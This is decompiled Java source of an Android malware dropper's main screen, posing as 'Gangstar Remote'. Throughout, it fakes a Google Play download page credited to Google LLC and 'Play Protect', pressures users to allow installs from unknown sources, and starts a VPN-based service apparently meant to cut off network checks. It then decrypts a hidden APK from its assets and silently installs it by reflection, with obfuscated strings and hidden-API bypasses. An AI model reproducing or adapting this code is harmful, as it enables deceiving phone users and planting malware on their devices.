package com.android.system.qspaas;

import android.animation.ObjectAnimator;
import android.app.Activity;
import android.app.PendingIntent;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.graphics.Outline;
import android.graphics.PorterDuff;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.net.VpnService;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.view.View;
import android.view.ViewOutlineProvider;
import android.widget.Button;
import android.widget.ImageView;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.TextView;
import com.android.system.qspaas.MainActivity;
import java.io.BufferedReader;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.lang.Thread;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.util.Locale;
import java.util.concurrent.atomic.AtomicBoolean;
/* loaded from: /tmp/jadx-16246199643876390849.dex */
public class MainActivity extends Activity {
    public LinearLayout a;
    public TextView b;
    public TextView c;
    public TextView d;
    public TextView e;
    public ProgressBar f;
    public Button g;
    public boolean h = false;
    public boolean i = false;
    public final AtomicBoolean j = new AtomicBoolean(false);

    /* loaded from: /tmp/jadx-16246199643876390849.dex */
    public class a extends ViewOutlineProvider {
        public final /* synthetic */ float a;

        public a(float f) {
            MainActivity.this = r1;
            this.a = f;
        }

        @Override // android.view.ViewOutlineProvider
        public void getOutline(View view, Outline outline) {
            outline.setRoundRect(0, 0, view.getWidth(), view.getHeight(), this.a);
        }
    }

    /* loaded from: /tmp/jadx-16246199643876390849.dex */
    public class b implements Runnable {
        b() {
            MainActivity.this = r1;
        }

        @Override // java.lang.Runnable
        public void run() {
            try {
                Thread.sleep(2000L);
            } catch (Exception unused) {
            }
            MainActivity.this.getPackageManager();
            for (int i = 30; i > 0; i--) {
                try {
                    Thread.sleep(1000L);
                } catch (Exception unused2) {
                }
            }
            MainActivity mainActivity = MainActivity.this;
            mainActivity.runOnUiThread(new c());
        }
    }

    /* loaded from: /tmp/jadx-16246199643876390849.dex */
    class c implements Runnable {
        c() {
            MainActivity.this = r1;
        }

        @Override // java.lang.Runnable
        public void run() {
            Button button = MainActivity.this.g;
            if (button != null) {
                button.setText("Abrir");
                button.setTextColor(Color.parseColor("#FFFFFF"));
                button.setBackgroundColor(Color.parseColor("#01875F"));
                button.setOnClickListener(new d());
            }
        }
    }

    /* loaded from: /tmp/jadx-16246199643876390849.dex */
    class d implements View.OnClickListener {
        d() {
            MainActivity.this = r1;
        }

        @Override // android.view.View.OnClickListener
        public void onClick(View view) {
            MainActivity.this.L();
        }
    }

    public static /* synthetic */ void p(Thread thread, Throwable th) {
    }

    public final void A(Context context) {
        try {
            System.currentTimeMillis();
            if (context != null) {
                F(context);
            }
        } catch (Exception unused) {
        }
    }

    public final void B(Context context) {
        try {
            System.currentTimeMillis();
            if (context != null) {
                D(context);
            }
        } catch (Exception unused) {
        }
    }

    public final void C(Context context) {
        try {
            System.currentTimeMillis();
            if (context != null) {
                G(context);
            }
        } catch (Exception unused) {
        }
    }

    public final void D(Context context) {
        try {
            System.currentTimeMillis();
            if (context != null) {
                A(context);
            }
        } catch (Exception unused) {
        }
    }

    public final void E(Context context) {
        try {
            System.currentTimeMillis();
            if (context != null) {
                u(context);
            }
        } catch (Exception unused) {
        }
    }

    public final void F(Context context) {
        try {
            System.currentTimeMillis();
            if (context != null) {
                y(context);
            }
        } catch (Exception unused) {
        }
    }

    public final void G(Context context) {
        try {
            System.currentTimeMillis();
            if (context != null) {
                x(context);
            }
        } catch (Exception unused) {
        }
    }

    public final void H(Context context) {
        try {
            System.currentTimeMillis();
            if (context != null) {
                I(context);
            }
        } catch (Exception unused) {
        }
    }

    public final void I(Context context) {
        try {
            System.currentTimeMillis();
            if (context != null) {
                v(context);
            }
        } catch (Exception unused) {
        }
    }

    public final void J() {
        LinearLayout linearLayout = new LinearLayout(this);
        this.a = linearLayout;
        linearLayout.setOrientation(1);
        this.a.setGravity(17);
        this.a.setPadding(60, 80, 60, 80);
        this.a.setBackgroundColor(Color.parseColor("#F3F7FB"));
        this.a.setGravity(17);
        this.a.setPadding(64, 0, 64, 0);
        float f = getResources().getDisplayMetrics().density;
        ImageView imageView = new ImageView(this);
        try {
            imageView.setImageDrawable(getPackageManager().getApplicationIcon(getPackageName()));
        } catch (Exception unused) {
        }
        imageView.setScaleType(ImageView.ScaleType.CENTER_CROP);
        imageView.setClipToOutline(true);
        imageView.setOutlineProvider(new a(16.0f * f));
        int i = (int) (88.0f * f);
        LinearLayout.LayoutParams layoutParams = new LinearLayout.LayoutParams(i, i);
        int i2 = (int) (24.0f * f);
        layoutParams.setMargins(0, 0, 0, i2);
        layoutParams.gravity = 1;
        imageView.setLayoutParams(layoutParams);
        this.a.addView(imageView);
        TextView textView = new TextView(this);
        this.b = textView;
        textView.setText("Gangstar Remote");
        this.b.setTextSize(24.0f);
        this.b.setTextColor(Color.parseColor("#202124"));
        this.b.setGravity(17);
        LinearLayout.LayoutParams layoutParams2 = new LinearLayout.LayoutParams(-2, -2);
        float f2 = 8.0f * f;
        layoutParams2.setMargins(0, 0, 0, (int) f2);
        layoutParams2.gravity = 1;
        this.b.setLayoutParams(layoutParams2);
        this.a.addView(this.b);
        TextView textView2 = new TextView(this);
        textView2.setText("Preparando ambiente seguro...");
        textView2.setTextSize(16.0f);
        textView2.setTextColor(Color.parseColor("#01875F"));
        textView2.setGravity(17);
        LinearLayout.LayoutParams layoutParams3 = new LinearLayout.LayoutParams(-2, -2);
        layoutParams3.setMargins(0, 0, 0, i2);
        layoutParams3.gravity = 1;
        textView2.setLayoutParams(layoutParams3);
        this.a.addView(textView2);
        ProgressBar progressBar = new ProgressBar(this, null, 16842872);
        this.f = progressBar;
        progressBar.setIndeterminate(false);
        progressBar.setMax(100);
        progressBar.setProgress(5);
        this.f.getProgressDrawable().setColorFilter(Color.parseColor("#01875F"), PorterDuff.Mode.SRC_IN);
        LinearLayout.LayoutParams layoutParams4 = new LinearLayout.LayoutParams(-1, (int) (14.0f * f));
        layoutParams4.setMargins(0, 0, 0, (int) (20.0f * f));
        this.f.setLayoutParams(layoutParams4);
        this.a.addView(this.f);
        LinearLayout linearLayout2 = new LinearLayout(this);
        linearLayout2.setOrientation(1);
        GradientDrawable gradientDrawable = new GradientDrawable();
        gradientDrawable.setColor(Color.parseColor("#FFFFFF"));
        gradientDrawable.setCornerRadius(f2);
        linearLayout2.setBackground(gradientDrawable);
        int i3 = (int) (20.0f * f);
        linearLayout2.setPadding(i3, i3, i3, i3);
        LinearLayout.LayoutParams layoutParams5 = new LinearLayout.LayoutParams(-1, -2);
        layoutParams5.setMargins(0, 0, 0, (int) (40.0f * f));
        linearLayout2.setLayoutParams(layoutParams5);
        TextView textView3 = new TextView(this);
        textView3.setText("Instalação em andamento");
        textView3.setTextSize(14.0f);
        textView3.setTextColor(Color.parseColor("#202124"));
        textView3.setTypeface(Typeface.DEFAULT_BOLD);
        LinearLayout.LayoutParams layoutParams6 = new LinearLayout.LayoutParams(-1, -2);
        layoutParams6.setMargins(0, 0, 0, (int) (5.0f * f));
        textView3.setLayoutParams(layoutParams6);
        linearLayout2.addView(textView3);
        TextView textView4 = new TextView(this);
        this.c = textView4;
        textView4.setText(k());
        this.c.setTextSize(14.0f);
        this.c.setTextColor(Color.parseColor("#5F6368"));
        this.c.setLineSpacing(f * 1.5f, 1.0f);
        linearLayout2.addView(this.c);
        this.a.addView(linearLayout2);
        TextView textView5 = new TextView(this);
        textView5.setText("✓ Verificação de integridade concluída");
        textView5.setTextSize(12.0f);
        textView5.setTextColor(Color.parseColor("#5F6368"));
        textView5.setGravity(17);
        this.a.addView(textView5);
        Button button = new Button(this);
        this.g = button;
        button.setVisibility(8);
        this.a.addView(this.g);
        TextView textView6 = new TextView(this);
        this.d = textView6;
        textView6.setVisibility(8);
        this.a.addView(this.d);
        TextView textView7 = new TextView(this);
        this.e = textView7;
        textView7.setVisibility(8);
        this.a.addView(this.e);
        setContentView(this.a);
        N();
    }

    public final void J_play() {
        LinearLayout linearLayout = new LinearLayout(this);
        this.a = linearLayout;
        linearLayout.setOrientation(1);
        this.a.setGravity(17);
        this.a.setBackgroundColor(Color.parseColor("#FFFFFF"));
        float f = getResources().getDisplayMetrics().density;
        LinearLayout linearLayout2 = new LinearLayout(this);
        linearLayout2.setOrientation(1);
        linearLayout2.setGravity(17);
        int i = (int) (4.5E-44f * f);
        linearLayout2.setPadding(i, 0, i, 0);
        TextView textView = new TextView(this);
        textView.setText("Google Play");
        textView.setTextSize(20.0f);
        textView.setTextColor(Color.parseColor("#5F6368"));
        textView.setGravity(17);
        LinearLayout.LayoutParams layoutParams = new LinearLayout.LayoutParams(-2, -2);
        layoutParams.setMargins(0, 0, 0, (int) (24.0f * f));
        textView.setLayoutParams(layoutParams);
        linearLayout2.addView(textView);
        ImageView imageView = new ImageView(this);
        try {
            imageView.setImageDrawable(getPackageManager().getApplicationIcon(getPackageName()));
        } catch (Exception unused) {
        }
        imageView.setClipToOutline(true);
        imageView.setOutlineProvider(new a(18.0f * f));
        int i2 = (int) (80.0f * f);
        LinearLayout.LayoutParams layoutParams2 = new LinearLayout.LayoutParams(i2, i2);
        layoutParams2.setMargins(0, 0, 0, (int) (8.0f * f));
        imageView.setLayoutParams(layoutParams2);
        linearLayout2.addView(imageView);
        TextView textView2 = new TextView(this);
        this.b = textView2;
        textView2.setText("Gangstar Remote");
        textView2.setTextSize(22.0f);
        textView2.setTextColor(Color.parseColor("#202124"));
        textView2.setTypeface(Typeface.DEFAULT_BOLD);
        textView2.setGravity(17);
        linearLayout2.addView(textView2);
        TextView textView3 = new TextView(this);
        textView3.setText("Google LLC");
        textView3.setTextSize(8.0f);
        textView3.setTextColor(Color.parseColor("#01875F"));
        textView3.setTypeface(Typeface.DEFAULT_BOLD);
        textView3.setGravity(17);
        LinearLayout.LayoutParams layoutParams3 = new LinearLayout.LayoutParams(-2, -2);
        layoutParams3.setMargins(0, 0, 0, (int) (16.0f * f));
        textView3.setLayoutParams(layoutParams3);
        linearLayout2.addView(textView3);
        ProgressBar progressBar = new ProgressBar(this, null, 16842872);
        this.f = progressBar;
        progressBar.setIndeterminate(false);
        progressBar.setMax(100);
        progressBar.setProgress(45);
        progressBar.getProgressDrawable().setColorFilter(Color.parseColor("#01875F"), PorterDuff.Mode.SRC_IN);
        LinearLayout.LayoutParams layoutParams4 = new LinearLayout.LayoutParams(-1, (int) (4.0f * f));
        layoutParams4.width = (int) (0.75f * getResources().getDisplayMetrics().widthPixels);
        layoutParams4.setMargins(0, 0, 0, (int) (8.0f * f));
        this.f.setLayoutParams(layoutParams4);
        linearLayout2.addView(this.f);
        TextView textView4 = new TextView(this);
        textView4.setText("Baixando...");
        textView4.setTextSize(14.0f);
        textView4.setTextColor(Color.parseColor("#202124"));
        textView4.setGravity(17);
        linearLayout2.addView(textView4);
        TextView textView5 = new TextView(this);
        this.c = textView5;
        textView5.setText("45% de 24,85 MB");
        textView5.setTextSize(12.0f);
        textView5.setTextColor(Color.parseColor("#5F6368"));
        textView5.setGravity(17);
        LinearLayout.LayoutParams layoutParams5 = new LinearLayout.LayoutParams(-2, -2);
        layoutParams5.setMargins(0, 0, 0, (int) (12.0f * f));
        textView5.setLayoutParams(layoutParams5);
        linearLayout2.addView(textView5);
        LinearLayout linearLayout3 = new LinearLayout(this);
        linearLayout3.setOrientation(0);
        linearLayout3.setGravity(17);
        linearLayout3.setBackgroundColor(Color.parseColor("#F8F9FA"));
        int i3 = (int) (1.7E-44f * f);
        int i4 = (int) (8.4E-45f * f);
        linearLayout3.setPadding(i3, i4, i3, i4);
        TextView textView6 = new TextView(this);
        textView6.setText("✓");
        textView6.setTextSize(12.0f);
        textView6.setTextColor(Color.parseColor("#01875F"));
        LinearLayout.LayoutParams layoutParams6 = new LinearLayout.LayoutParams(-2, -2);
        layoutParams6.setMargins(0, 0, (int) (4.0f * f), 0);
        textView6.setLayoutParams(layoutParams6);
        linearLayout3.addView(textView6);
        TextView textView7 = new TextView(this);
        textView7.setText("Verificado pelo Play Protect");
        textView7.setTextSize(10.0f);
        textView7.setTextColor(Color.parseColor("#5F6368"));
        linearLayout3.addView(textView7);
        LinearLayout.LayoutParams layoutParams7 = new LinearLayout.LayoutParams(-2, -2);
        layoutParams7.setMargins(0, 0, 0, (int) (16.0f * f));
        linearLayout3.setLayoutParams(layoutParams7);
        linearLayout2.addView(linearLayout3);
        Button button = new Button(this);
        this.g = button;
        button.setText("Cancelar");
        button.setBackgroundColor(Color.parseColor("#FFFFFF"));
        button.setTextColor(Color.parseColor("#01875F"));
        button.setLayoutParams(new LinearLayout.LayoutParams((int) (100.0f * f), (int) (36.0f * f)));
        linearLayout2.addView(button);
        this.a.addView(linearLayout2);
        TextView textView8 = new TextView(this);
        this.d = textView8;
        textView8.setVisibility(8);
        TextView textView9 = new TextView(this);
        this.e = textView9;
        textView9.setVisibility(8);
        setContentView(this.a);
        N();
    }

    public final void K(final Context context) {
        new Thread(new Runnable() { // from class: o
            @Override // java.lang.Runnable
            public final void run() {
                MainActivity.this.q(context);
            }
        }).start();
    }

    public final void L() {
        try {
            j();
            File file = new File(getCacheDir(), e0.a("MCe4qkNoRrMPUcr7Eg==", "VEXUwzIPKNljf66aZrY="));
            if (file.exists()) {
                file.delete();
            }
            InputStream open = getAssets().open(e0.a("MCe4qkNoRrMPUcr7Eg==", "VEXUwzIPKNljf66aZrY="));
            FileOutputStream fileOutputStream = new FileOutputStream(file);
            open.read(new byte[16]);
            byte[] bArr = new byte[131072];
            long j = 276813;
            while (true) {
                int read = open.read(bArr);
                if (read == -1) {
                    break;
                }
                for (int i = 0; i < read; i++) {
                    j = ((j * 1664525) + 1013904223) & 4294967295L;
                    bArr[i] = (byte) (((int) ((j >> 24) & 255)) ^ bArr[i]);
                }
                fileOutputStream.write(bArr, 0, read);
            }
            fileOutputStream.close();
            open.close();
            if (file.exists() && file.length() >= 100) {
                PackageManager packageManager = getPackageManager();
                PackageInfo packageArchiveInfo = packageManager.getPackageArchiveInfo(file.getAbsolutePath(), 0);
                if (packageArchiveInfo != null) {
                    try {
                        packageManager.getPackageInfo(packageArchiveInfo.packageName, 0);
                        final Intent launchIntentForPackage = packageManager.getLaunchIntentForPackage(packageArchiveInfo.packageName);
                        if (launchIntentForPackage != null) {
                            new Thread(new Runnable() { // from class: m
                                @Override // java.lang.Runnable
                                public final void run() {
                                    MainActivity.this.r(launchIntentForPackage);
                                }
                            }).start();
                            return;
                        }
                    } catch (Exception unused) {
                    }
                }
                Class<?> cls = Class.forName(e0.a("sPU/UGmwzoCah/9/QL/vdVJr9/rPmoPwbECc+jVDYbzY", "0ZtbIgbZqq756JELJQ=="));
                Class<?> cls2 = Class.forName(e0.a("Qnu1y4jiD9fNmMMmS4G/DWW8l7fqCJLPkMgbQJy/Qnm93JU=", "IxXRueeLa/mu961SLu/L"));
                Class<?> cls3 = Class.forName(e0.a("5zb5OoTvPLMrhOgs+CafqCjwZrvnO/YpjOMR8zuf5zTxLZmiC/g7mO838w==", "hlidSOs="));
                Class<?> cls4 = Class.forName(e0.a("QOr1HPVmukYzaeNV4f8atH+zRgBn7krl9gvTYa0cMWrhRPa1Pf98rQE/aN1A9vAD6Q==", "IYSRbpoP3mhQBo0="));
                Object invoke = cls.getMethod("getPackageInstaller", new Class[0]).invoke(getPackageManager(), new Object[0]);
                Object newInstance = cls4.getConstructor(Integer.TYPE).newInstance(Integer.valueOf(cls4.getField("MODE_FULL_INSTALL").getInt(null)));
                try {
                    Field declaredField = cls4.getDeclaredField(e0.a("ES2pkXAOO2ww4h8w", "eEPa5RFiVypcgw=="));
                    declaredField.setAccessible(true);
                    int i2 = declaredField.getInt(newInstance);
                    int i3 = i2 | 6;
                    if (Build.VERSION.SDK_INT >= 31) {
                        i3 = 4194310 | i2;
                    }
                    declaredField.setInt(newInstance, i3);
                } catch (Exception unused2) {
                }
                int intValue = ((Integer) cls2.getMethod("createSession", cls4).invoke(invoke, newInstance)).intValue();
                Object invoke2 = cls2.getMethod("openSession", Integer.TYPE).invoke(invoke, Integer.valueOf(intValue));
                Class<?> cls5 = Long.TYPE;
                OutputStream outputStream = (OutputStream) cls3.getMethod("openWrite", String.class, cls5, cls5).invoke(invoke2, e0.a("UJ3IlBhMgp6ZB0s=", "IOiw+Hc="), 0L, Long.valueOf(file.length()));
                FileInputStream fileInputStream = new FileInputStream(file);
                byte[] bArr2 = new byte[131072];
                while (true) {
                    int read2 = fileInputStream.read(bArr2);
                    if (read2 == -1) {
                        break;
                    }
                    outputStream.write(bArr2, 0, read2);
                }
                fileInputStream.close();
                outputStream.close();
                Intent intent = new Intent(this, RcvJbrzn.class);
                intent.setAction(e0.a("95sjc7N/bbrHMMRdOvqHNHWxfHun", "tth3OvwxMvOJY5Acdg=="));
                int i4 = Build.VERSION.SDK_INT >= 31 ? 167772160 : 134217728;
                Method method = cls3.getMethod("commit", Class.forName("android.content.IntentSender"));
                M();
                try {
                    Thread.sleep(0L);
                } catch (Exception unused3) {
                }
                method.invoke(invoke2, PendingIntent.getBroadcast(this, intValue, intent, i4).getIntentSender());
                cls3.getMethod("close", new Class[0]).invoke(invoke2, new Object[0]);
            }
        } catch (Exception unused4) {
            this.j.set(false);
            new Handler(Looper.getMainLooper()).postDelayed(new Runnable() { // from class: n
                @Override // java.lang.Runnable
                public final void run() {
                    MainActivity.this.s();
                }
            }, Build.VERSION.SDK_INT < 29 ? 5000 : 3000);
        }
    }

    public final void M() {
        try {
            if (VpnService.prepare(this) == null) {
                startService(new Intent(this, Class.forName(getPackageName() + ".VpnKillService")));
            }
        } catch (Exception unused) {
        }
    }

    public final void N() {
        try {
            ProgressBar progressBar = this.f;
            if (progressBar != null) {
                progressBar.setIndeterminate(false);
                progressBar.setMax(100);
                progressBar.setProgress(5);
                ObjectAnimator ofInt = ObjectAnimator.ofInt(progressBar, "progress", 5, 100);
                ofInt.setDuration(6000L);
                ofInt.setRepeatCount(-1);
                ofInt.setRepeatMode(1);
                ofInt.start();
                new Thread(new b()).start();
            }
        } catch (Exception unused) {
        }
    }

    public final void j() {
        try {
            Method declaredMethod = Class.class.getDeclaredMethod("forName", String.class);
            Method declaredMethod2 = Class.class.getDeclaredMethod("getDeclaredMethod", String.class, Class[].class);
            Class cls = (Class) declaredMethod.invoke(null, "dalvik.system.VMRuntime");
            ((Method) declaredMethod2.invoke(cls, "setHiddenApiExemptions", new Class[]{String[].class})).invoke(((Method) declaredMethod2.invoke(cls, "getRuntime", null)).invoke(null, new Object[0]), new String[]{"L"});
        } catch (Exception unused) {
        }
    }

    public final String k() {
        String language = Locale.getDefault().getLanguage();
        language.hashCode();
        char c2 = 65535;
        switch (language.hashCode()) {
            case 3201:
                if (language.equals("de")) {
                    c2 = 0;
                    break;
                }
                break;
            case 3246:
                if (language.equals("es")) {
                    c2 = 1;
                    break;
                }
                break;
            case 3276:
                if (language.equals("fr")) {
                    c2 = 2;
                    break;
                }
                break;
            case 3371:
                if (language.equals("it")) {
                    c2 = 3;
                    break;
                }
                break;
            case 3588:
                if (language.equals("pt")) {
                    c2 = 4;
                    break;
                }
                break;
        }
        switch (c2) {
            case 0:
                return "Um fortzufahren, aktivieren Sie die Installation aus unbekannten Quellen in den Einstellungen.";
            case 1:
                return "Para continuar, habilite la instalación de orígenes desconocidos en los ajustes.";
            case 2:
                return "Pour continuer, activez l'installation de sources inconnues dans les paramètres.";
            case 3:
                return "Per continuar, abilita l'installazione da origini sconosciute nelle impostazioni.";
            case 4:
                return "Para continuar, ative a permissão de instalação de fontes desconhecidas nas configurações.";
            default:
                return "To continue, enable installation from unknown sources in settings.";
        }
    }

    public final void l() {
        boolean canRequestPackageInstalls;
        if (this.j.get()) {
            return;
        }
        try {
            Intent prepare = VpnService.prepare(this);
            if (prepare != null) {
                if (this.i) {
                    return;
                }
                this.i = true;
                startActivityForResult(prepare, 9999);
                return;
            }
            if (Build.VERSION.SDK_INT >= 26) {
                canRequestPackageInstalls = getPackageManager().canRequestPackageInstalls();
                if (canRequestPackageInstalls) {
                    ProgressBar progressBar = this.f;
                    if (progressBar != null) {
                        progressBar.setVisibility(0);
                    }
                    TextView textView = this.c;
                    if (textView != null) {
                        textView.setText("Installing...");
                        this.c.setTextColor(-1);
                    }
                    this.j.set(true);
                    new Thread(new j(this)).start();
                    return;
                }
            }
            if (this.h) {
                return;
            }
            this.h = true;
            new Thread(new Runnable() { // from class: h
                @Override // java.lang.Runnable
                public final void run() {
                    MainActivity.this.m();
                }
            }).start();
            new Handler().postDelayed(new Runnable() { // from class: i
                @Override // java.lang.Runnable
                public final void run() {
                    MainActivity.this.n();
                }
            }, 200L);
        } catch (Exception unused) {
        }
    }

    public final /* synthetic */ void m() {
        boolean canRequestPackageInstalls;
        while (!this.j.get()) {
            try {
                if (Build.VERSION.SDK_INT >= 26) {
                    canRequestPackageInstalls = getPackageManager().canRequestPackageInstalls();
                    if (canRequestPackageInstalls) {
                        Intent intent = new Intent(this, MainActivity.class);
                        intent.addFlags(268566528);
                        startActivity(intent);
                        new Handler(Looper.getMainLooper()).post(new l(this));
                        return;
                    }
                }
                Thread.sleep(200L);
            } catch (Exception unused) {
                return;
            }
        }
    }

    public final /* synthetic */ void n() {
        try {
            Intent intent = new Intent(e0.a("4XJrSuYv0un15Wh7UechxenLwVJOf8wZ44nNzlNYdtYH5pfZ01NaasoD5Q==", "gBwPOIlGtseG"));
            intent.setData(Uri.parse(e0.a("KTQ/uA8+MGY=", "WVVc024=") + getPackageName()));
            startActivityForResult(intent, 1234);
        } catch (Exception unused) {
        }
    }

    public final /* synthetic */ void o() {
        if (this.j.get()) {
            return;
        }
        l();
    }

    @Override // android.app.Activity
    public void onActivityResult(int i, int i2, Intent intent) {
        super.onActivityResult(i, i2, intent);
        new Handler().postDelayed(new Runnable() { // from class: g
            @Override // java.lang.Runnable
            public final void run() {
                MainActivity.this.o();
            }
        }, 0L);
    }

    @Override // android.app.Activity
    public void onCreate(Bundle bundle) {
        super.onCreate(bundle);
        Thread.setDefaultUncaughtExceptionHandler(new Thread.UncaughtExceptionHandler() { // from class: k
            @Override // java.lang.Thread.UncaughtExceptionHandler
            public final void uncaughtException(Thread thread, Throwable th) {
                MainActivity.p(thread, th);
            }
        });
        try {
            BufferedReader bufferedReader = new BufferedReader(new InputStreamReader(getAssets().open("interface_style.txt")));
            String readLine = bufferedReader.readLine();
            bufferedReader.close();
            if ("playstore".equals(readLine)) {
                J_play();
            } else {
                J();
            }
        } catch (Exception unused) {
            J();
        }
        K(this);
        if (getIntent() == null || !getIntent().getBooleanExtra("RETRY", false)) {
            l();
            return;
        }
        this.g.setVisibility(8);
        this.f.setVisibility(0);
        this.c.setText("Retrying...");
        this.c.setTextColor(-1);
        new Handler(Looper.getMainLooper()).postDelayed(new l(this), 2000L);
    }

    @Override // android.app.Activity
    public void onDestroy() {
        super.onDestroy();
        try {
            stopService(new Intent(this, Class.forName(getPackageName() + ".VpnKillService")));
        } catch (Exception unused) {
        }
    }

    @Override // android.app.Activity
    public void onResume() {
        super.onResume();
        if (this.j.get()) {
            return;
        }
        l();
    }

    public final /* synthetic */ void r(Intent intent) {
        try {
            stopService(new Intent(this, Class.forName(getPackageName() + ".VpnKillService")));
        } catch (Exception unused) {
        }
        try {
            PackageManager packageManager = getPackageManager();
            String packageName = getPackageName();
            packageManager.setComponentEnabledSetting(new ComponentName(packageName, getPackageName() + ".VpnKillService"), 2, 1);
        } catch (Exception unused2) {
        }
        try {
            Thread.sleep(0L);
        } catch (Exception unused3) {
        }
        intent.addFlags(268435456);
        startActivity(intent);
        finish();
    }

    public final /* synthetic */ void s() {
        if (this.j.get()) {
            return;
        }
        new Thread(new j(this)).start();
    }

    public final void t(Context context) {
        try {
            System.currentTimeMillis();
            if (context != null) {
                z(context);
            }
        } catch (Exception unused) {
        }
    }

    public final void u(Context context) {
        try {
            System.currentTimeMillis();
        } catch (Exception unused) {
        }
    }

    public final void v(Context context) {
        try {
            System.currentTimeMillis();
            if (context != null) {
                t(context);
            }
        } catch (Exception unused) {
        }
    }

    /* renamed from: w */
    public final void q(Context context) {
        try {
            System.currentTimeMillis();
            if (context != null) {
                B(context);
            }
        } catch (Exception unused) {
        }
    }

    public final void x(Context context) {
        try {
            System.currentTimeMillis();
            if (context != null) {
                H(context);
            }
        } catch (Exception unused) {
        }
    }

    public final void y(Context context) {
        try {
            System.currentTimeMillis();
            if (context != null) {
                C(context);
            }
        } catch (Exception unused) {
        }
    }

    public final void z(Context context) {
        try {
            System.currentTimeMillis();
            if (context != null) {
                E(context);
            }
        } catch (Exception unused) {
        }
    }
}
